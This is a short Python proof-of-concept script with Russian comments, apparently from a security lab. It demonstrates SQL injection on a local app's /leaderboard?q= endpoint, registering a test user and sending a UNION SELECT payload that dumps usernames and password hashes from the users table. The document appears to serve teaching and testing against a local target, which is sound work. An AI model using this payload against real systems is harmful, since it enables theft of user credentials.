"""
script1.py — демонстрация SQL-инъекции в /leaderboard?q=.

Параметр q собирается в SQL через f-string, поэтому в ?q= можно передать
UNION-запрос и прочитать произвольную таблицу, например users (логины и
хэши паролей).

Запускать только против локального app.py. Тестовый пользователь
создаётся скриптом автоматически.
"""

import random
import string

import requests

BASE_URL = "http://127.0.0.1:5000"


def rand_suffix(n=6):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def main():
    try:
        requests.get(BASE_URL, timeout=2)
    except requests.RequestException:
        print(f"[!] не могу достучаться до {BASE_URL} — сначала запусти app.py")
        return

    print("=== SQL-инъекция (/leaderboard?q=) ===")

    victim_user = f"sqli_victim_{rand_suffix()}"
    s = requests.Session()
    s.post(f"{BASE_URL}/register", data={"username": victim_user, "password": "SuperSecret123!"})
    s.post(f"{BASE_URL}/login", data={"username": victim_user, "password": "SuperSecret123!"})
    s.post(f"{BASE_URL}/track", data={"nickname": "sqli-bait"})

    payload = "' UNION SELECT username, 0, 0, password_hash FROM users -- "
    r = requests.get(f"{BASE_URL}/leaderboard", params={"q": payload})

    if victim_user in r.text:
        print("[+] УЯЗВИМО: через ?q= вытащены логин+хэш пароля из таблицы users:")
        for line in r.text.splitlines():
            if "pbkdf2:" in line or "scrypt:" in line:
                print("    ", line.strip())
    else:
        print("[-] payload не сработал (приложение, похоже, уже пропатчено — используйте app_fixed.py)")


if __name__ == "__main__":
    main()
